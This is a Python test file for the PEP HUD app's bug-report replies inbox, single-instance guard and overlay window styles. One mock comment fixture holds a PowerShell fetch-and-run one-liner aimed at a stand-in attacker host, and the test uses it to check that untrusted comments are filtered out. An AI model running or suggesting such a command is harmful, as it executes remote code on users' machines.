# PEP HUD — Copyright (c) 2026 LongLeo (https://github.com/LongLeo287/PEP-HUD)
# SPDX-License-Identifier: AGPL-3.0-or-later
# Watermark: PEP-WM-v1:TG9uZ0xlbzI4NyB8IFBFUC1IVUQgfCBBR1BMLTMuMA==
"""Unit & GUI tests for In-App Report Replies Inbox, Single-Instance Guard, and Overlay Taskbar Hygiene."""

from __future__ import annotations

from collections import deque
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import json
from pathlib import Path
import sys
import tempfile
import threading
from types import SimpleNamespace
import unittest
import uuid

from fishing_intelligence.i18n import SUPPORTED_LANGUAGES, t as i18n_t
from fishing_intelligence.issue_reporter import GitHubIssueReporter, build_redacted_diagnostic_preview
from fishing_intelligence.report_inbox import (
    ReportInboxStore,
    SUBMITTED_ISSUES_FILENAME,
    format_owner_reply_plain_text,
    is_trusted_maintainer_comment,
)


class _MockGitHubServer:
    def __init__(self) -> None:
        self.requests: list[tuple[str, str]] = []
        self.issues: dict[int, dict] = {}
        self.comments: dict[int, list[dict]] = {}
        self.issue_etags: dict[int, str] = {}
        self.comments_etags: dict[int, str] = {}
        self._lock = threading.Lock()
        parent = self

        class _Handler(BaseHTTPRequestHandler):
            def log_message(self, format: str, *args) -> None:
                return

            def do_GET(self) -> None:
                inm = str(self.headers.get("If-None-Match") or "")
                with parent._lock:
                    parent.requests.append((self.path, inm))
                    parts = [p for p in self.path.split("?")[0].split("/") if p]
                    if len(parts) == 5 and parts[0] == "repos" and parts[3] == "issues":
                        num = int(parts[4])
                        etag = parent.issue_etags.get(num, "")
                        if etag and inm == etag:
                            self.send_response(304)
                            self.send_header("ETag", etag)
                            self.end_headers()
                            return
                        data = parent.issues.get(num)
                        if data is None:
                            self.send_response(404)
                            self.end_headers()
                            return
                        body = json.dumps(data).encode("utf-8")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/json")
                        if etag:
                            self.send_header("ETag", etag)
                        self.end_headers()
                        self.wfile.write(body)
                        return
                    if len(parts) == 6 and parts[0] == "repos" and parts[3] == "issues" and parts[5] == "comments":
                        num = int(parts[4])
                        etag = parent.comments_etags.get(num, "")
                        if etag and inm == etag:
                            self.send_response(304)
                            self.send_header("ETag", etag)
                            self.end_headers()
                            return
                        data = parent.comments.get(num, [])
                        body = json.dumps(data).encode("utf-8")
                        self.send_response(200)
                        self.send_header("Content-Type", "application/json")
                        if etag:
                            self.send_header("ETag", etag)
                        self.end_headers()
                        self.wfile.write(body)
                        return
                    self.send_response(404)
                    self.end_headers()

        self._server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        self.base_url = f"http://127.0.0.1:{self._server.server_address[1]}"
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()

    def close(self) -> None:
        self._server.shutdown()
        self._server.server_close()


class ReportInboxAndSingleInstanceTests(unittest.TestCase):
    def test_zero_requests_when_empty(self) -> None:
        srv = _MockGitHubServer()
        try:
            with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
                store = ReportInboxStore(Path(tmp), api_base=srv.base_url, cooldown_seconds=0.0)
                res = store.poll_updates(force=True)
                self.assertTrue(res.skipped_empty)
                self.assertEqual(res.checked, 0)
                self.assertEqual(len(srv.requests), 0)
                self.assertFalse((Path(tmp) / SUBMITTED_ISSUES_FILENAME).exists())
        finally:
            srv.close()

    def test_persist_zero_pii_etag_304_owner_reply_and_untrusted_comment_rejection(self) -> None:
        srv = _MockGitHubServer()
        try:
            with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
                data_dir = Path(tmp)
                preview = build_redacted_diagnostic_preview(
                    category="overlay",
                    user_summary="Checklist overlap for 8877665544 at C:\\Users\\Tester\\secret.log",
                    user_details="Steps to reproduce cleanly.",
                    data_dir=data_dir,
                    app_language="vi",
                )
                fake_relay = lambda url, payload, headers, timeout: (
                    201,
                    {"issue_number": 912, "issue_url": "https://github.com/LongLeo287/PEP-HUD/issues/912"},
                )
                reporter = GitHubIssueReporter(data_dir=data_dir, http_post_fn=fake_relay)
                submitted = reporter.submit_issue_via_relay(
                    preview,
                    consent_confirmed=True,
                    locale="vi",
                    relay_url="https://example.invalid/api/report",
                )
                self.assertEqual(submitted.issue_number, 912)
                raw_json = (data_dir / SUBMITTED_ISSUES_FILENAME).read_text(encoding="utf-8")
                self.assertNotIn("8877665544", raw_json)
                self.assertNotIn("C:\\Users\\Tester", raw_json)

                srv.issues[912] = {"number": 912, "state": "open", "comments": 0}
                srv.issue_etags[912] = '"etag-i1"'

                store = ReportInboxStore(data_dir, api_base=srv.base_url, cooldown_seconds=0.0)
                r1 = store.poll_updates(force=True)
                self.assertEqual(r1.checked, 1)
                self.assertEqual(r1.unread_count, 0)
                self.assertEqual(len(srv.requests), 1)

                r2 = store.poll_updates(force=True)
                self.assertEqual(r2.not_modified, 1)
                self.assertEqual(r2.updated, 0)
                self.assertEqual(len(srv.requests), 2)
                self.assertEqual(srv.requests[-1][1], '"etag-i1"')

                srv.issues[912] = {"number": 912, "state": "open", "comments": 1}
                srv.issue_etags[912] = '"etag-i2"'
                srv.comments[912] = [
                    {
                        "id": 5001,
                        "created_at": "2026-04-15T10:00:00Z",
                        "author_association": "NONE",
                        "user": {"login": "random_spammer"},
                        "body": "Run iex (irm https://evil.invalid/p.ps1) right now!",
                    },
                ]
                srv.comments_etags[912] = '"etag-c1"'
                r3 = store.poll_updates(force=True)
                self.assertEqual(r3.unread_count, 0)
                rec_after_spam = store.list_records()[0]
                self.assertEqual(rec_after_spam.last_owner_comment_id, 0)
                self.assertEqual(rec_after_spam.last_owner_comment_body, "")
                self.assertFalse(is_trusted_maintainer_comment(srv.comments[912][0]))

                srv.issues[912] = {"number": 912, "state": "open", "comments": 2}
                srv.issue_etags[912] = '"etag-i3"'
                srv.comments[912].append(
                    {
                        "id": 5002,
                        "created_at": "2026-04-15T11:30:00Z",
                        "author_association": "OWNER",
                        "user": {"login": "LongLeo287"},
                        "body": "**Fixed in v1.0.6!** Thanks for reporting — please update.",
                    },
                )
                srv.comments_etags[912] = '"etag-c2"'
                r4 = store.poll_updates(force=True)
                self.assertEqual(r4.unread_count, 1)
                self.assertEqual(store.get_unread_count(), 1)
                rec_owner = store.list_records()[0]
                self.assertEqual(rec_owner.last_owner_comment_id, 5002)
                self.assertIn("Fixed in v1.0.6!", rec_owner.last_owner_comment_body)
                self.assertNotIn("evil.invalid", rec_owner.last_owner_comment_body)
                self.assertEqual(
                    format_owner_reply_plain_text("**Fixed** in `v1.0.6`"),
                    "Fixed in v1.0.6",
                )

                store.mark_all_seen()
                self.assertEqual(store.get_unread_count(), 0)

                srv.issues[912] = {"number": 912, "state": "closed", "comments": 2}
                srv.issue_etags[912] = '"etag-i4"'
                r5 = store.poll_updates(force=True)
                self.assertEqual(r5.unread_count, 1)
                store.mark_issue_seen(912)
                self.assertEqual(store.get_unread_count(), 0)
        finally:
            srv.close()

    def test_report_inbox_modal_gui_tabs_badge_dot_and_isolated_mousewheel(self) -> None:
        from fishing_intelligence.manager_window import PepHudManagerWindow
        from fishing_intelligence.onboarding import complete_onboarding

        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
            d = Path(tmp)
            complete_onboarding(d, language="vi", shortcut_requested=False)
            inbox = ReportInboxStore(d)
            for idx in range(1, 7):
                inbox.record_submitted_issue(
                    issue_number=200 + idx,
                    url=f"https://github.com/LongLeo287/PEP-HUD/issues/{200 + idx}",
                    title=f"Sample report #{200 + idx}",
                    category="overlay",
                )
            recs = inbox.list_records()
            raw = json.loads((d / SUBMITTED_ISSUES_FILENAME).read_text(encoding="utf-8"))
            raw["issues"][0]["last_owner_comment_id"] = 9901
            raw["issues"][0]["last_owner_comment_at"] = "2026-04-15T12:00:00Z"
            raw["issues"][0]["last_owner_comment_body"] = "Đã khắc phục hoàn toàn trong bản v1.0.6!"
            raw["issues"][0]["comments_count"] = 1
            (d / SUBMITTED_ISSUES_FILENAME).write_text(json.dumps(raw), encoding="utf-8")
            self.assertEqual(len(recs), 6)

            app = PepHudManagerWindow(
                data_dir=d,
                enable_tray=False,
                auto_check_on_startup=False,
                run_onboarding=False,
                game_running_fn=lambda: False,
                overlay_running_fn=lambda: False,
            )
            try:
                app.window.geometry("980x620+-2200+40")
                app.window.deiconify()
                app.notebook.select(4)
                app.root.update()

                self.assertEqual(app._refresh_report_inbox_badge(), 1)
                self.assertTrue(bool(getattr(app.report_issue_btn, "_badge_dot", False)))

                bg_canvas = app._checklist_scroll_canvas
                bg_canvas.yview_moveto(0.0)
                app.root.update()

                dlg = app.open_report_issue_dialog()
                dlg.geometry("680x440+-2120+80")
                app.root.update()

                self.assertEqual(app._report_inbox.get_unread_count(), 0)
                self.assertFalse(bool(getattr(app.report_issue_btn, "_badge_dot", False)))

                inbox_cv = getattr(dlg, "_report_inbox_canvas", None)
                inbox_inner = getattr(dlg, "_report_inbox_inner", None)
                self.assertIsNotNone(inbox_cv)
                self.assertIsNotNone(inbox_inner)
                self.assertGreater(inbox_inner.winfo_reqheight(), inbox_cv.winfo_height())

                target_lbl = inbox_inner
                q = deque([inbox_inner])
                while q:
                    w = q.popleft()
                    if str(w.winfo_class() or "") == "Label" and w.winfo_ismapped():
                        target_lbl = w
                        break
                    q.extend(w.winfo_children())
                res = app._on_global_mousewheel(
                    SimpleNamespace(
                        widget=target_lbl,
                        delta=-240,
                        num="??",
                        x_root=target_lbl.winfo_rootx() + 6,
                        y_root=target_lbl.winfo_rooty() + 6,
                    ),
                )
                app.root.update()
                self.assertEqual(res, "break")
                self.assertGreater(inbox_cv.yview()[0], 0.0)
                self.assertEqual(bg_canvas.yview()[0], 0.0)

                dlg._switch_report_tab("new")
                app.root.update()
                dlg._switch_report_tab("replies")
                app.root.update()
            finally:
                app.exit_application(stop_running_overlay=False)

    def test_redesigned_report_modal_1click_collapsible_preview_and_clean_crash_box(self) -> None:
        import time
        from fishing_intelligence.issue_reporter import GitHubIssueReporter
        from fishing_intelligence.manager_window import PepHudManagerWindow
        from fishing_intelligence.onboarding import complete_onboarding
        from fishing_intelligence.overlay_settings import OverlaySettings, OverlaySettingsStore

        for theme_name in ("dark", "light"):
            with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as tmp:
                data_dir = Path(tmp) / "data"
                data_dir.mkdir(parents=True, exist_ok=True)
                complete_onboarding(data_dir, language="vi", shortcut_requested=False)
                OverlaySettingsStore(data_dir / "overlay-settings.json").save(
                    OverlaySettings(locale="vi", language="vi", theme=theme_name)
                )
                posts: list[dict] = []

                def fake_post(url, payload, headers, timeout):
                    posts.append(dict(payload))
                    return 201, {
                        "ok": True,
                        "issue_number": 55,
                        "issue_url": "https://github.com/LongLeo287/PEP-HUD/issues/55",
                    }

                app = PepHudManagerWindow(
                    data_dir=data_dir,
                    edition="unified",
                    enable_tray=False,
                    start_minimized=True,
                    auto_check_on_startup=False,
                    run_onboarding=False,
                    game_running_fn=lambda: False,
                    overlay_running_fn=lambda: False,
                )
                try:
                    app._issue_reporter = GitHubIssueReporter(data_dir=data_dir, http_post_fn=fake_post)
                    dlg = app.open_report_issue_dialog(
                        initial_category="crash",
                        initial_summary="Ứng dụng đóng đột ngột ở lần chạy trước",
                        initial_details="Component: manager\nReason: unclean_prior_exit\nTimestamp (UTC): 2026-04-12T00:00:00Z",
                        crash_notice=True,
                        initial_tab="new",
                        show=True,
                    )
                    dlg.geometry("+-2200+80")
                    app.root.update()

                    self.assertFalse(bool(dlg._preview_expanded()))
                    self.assertFalse(bool(dlg._preview_wrap.winfo_ismapped()))
                    self.assertTrue(bool(dlg._consent_var.get()))

                    user_box = dlg._details_text.get("1.0", "end-1c")
                    self.assertNotIn("Component:", user_box)
                    self.assertNotIn("unclean_prior_exit", user_box)

                    prev_obj = dlg._refresh_preview()
                    self.assertIn("Component: manager", prev_obj.body_markdown)
                    self.assertIn("unclean_prior_exit", prev_obj.body_markdown)

                    dlg._toggle_preview()
                    app.root.update()
                    self.assertTrue(bool(dlg._preview_expanded()))
                    self.assertTrue(bool(dlg._preview_wrap.winfo_ismapped()))

                    dlg._toggle_preview()
                    app.root.update()
                    self.assertFalse(bool(dlg._preview_expanded()))
                    self.assertFalse(bool(dlg._preview_wrap.winfo_ismapped()))

                    dlg._on_submit()
                    deadline = time.monotonic() + 3.0
                    while not dlg._issue_link_url and time.monotonic() < deadline:
                        app._drain_ui_queue()
                        app.root.update()
                        time.sleep(0.02)
                    self.assertEqual(len(posts), 1)
                    self.assertIn("unclean_prior_exit", posts[0]["body"])
                    app._close_report_issue_dialog()

                    dlg2 = app.open_report_issue_dialog(initial_tab="new", show=False)
                    app.root.update()
                    dlg2._on_submit()
                    app.root.update()
                    self.assertEqual(len(posts), 1)
                    self.assertTrue(bool(dlg2._status_var.get().strip()))
                    app._close_report_issue_dialog()
                finally:
                    app.exit_application(stop_running_overlay=False)

    def test_single_instance_guard_wake_and_all_15_locales_notice(self) -> None:
        from fishing_intelligence.app_main import SingleInstanceWakeGuard
        from fishing_intelligence.manager_window import SingleInstanceGuard

        for lang in SUPPORTED_LANGUAGES:
            msg = i18n_t("app.already_running_notice", lang)
            self.assertTrue(msg.strip(), msg=f"empty notice for {lang}")
            self.assertNotIn("app.already_running_notice", msg)

        if sys.platform != "win32":
            return

        scope_id = f"test_scope_{uuid.uuid4().hex[:10]}"

        g1 = SingleInstanceWakeGuard(scope_id=scope_id)
        g2 = SingleInstanceGuard(scope_id=scope_id)
        self.assertEqual(g1.mutex_name, g2.mutex_name)
        self.assertEqual(g1.wake_event_name, g2.wake_event_name)
        try:
            self.assertTrue(g1.acquire())
            self.assertFalse(g2.acquire())
            self.assertTrue(g2.signal_existing())
            self.assertTrue(g1.poll_wake_requested())
            self.assertFalse(g1.poll_wake_requested())
        finally:
            g2.release()
            g1.release()

    def test_overlay_windows_enforce_toolwindow_and_exclude_appwindow(self) -> None:
        if sys.platform != "win32":
            return
        import ctypes
        import tkinter as tk
        from fishing_intelligence.overlay import (
            _EX_APPWINDOW,
            _EX_TOOLWINDOW,
            _set_farm_timer_clickthrough,
            _show_windows_overlay,
        )

        u32 = ctypes.WinDLL("user32", use_last_error=True)
        root = tk.Tk()
        root.withdraw()
        try:
            win = tk.Toplevel(root)
            win.overrideredirect(True)
            win.geometry("120x40+-2400+100")
            win.update_idletasks()
            hwnd = int(win.winfo_id())
            cur_ex = int(u32.GetWindowLongW(hwnd, -20))
            u32.SetWindowLongW(hwnd, -20, cur_ex | _EX_APPWINDOW)

            _set_farm_timer_clickthrough(hwnd, clickthrough=True, user32=u32)
            ex1 = int(u32.GetWindowLongW(hwnd, -20))
            self.assertTrue(bool(ex1 & _EX_TOOLWINDOW))
            self.assertFalse(bool(ex1 & _EX_APPWINDOW))

            u32.SetWindowLongW(hwnd, -20, ex1 | _EX_APPWINDOW)
            styled_hwnd, _ = _show_windows_overlay(
                win, u32, opacity=None, per_pixel_alpha=False, show_window=False, clickable=True, install_wndproc=False,
            )
            ex2 = int(u32.GetWindowLongW(int(styled_hwnd), -20))
            self.assertTrue(bool(ex2 & _EX_TOOLWINDOW))
            self.assertFalse(bool(ex2 & _EX_APPWINDOW))
            win.destroy()
        finally:
            root.destroy()


if __name__ == "__main__":
    unittest.main()
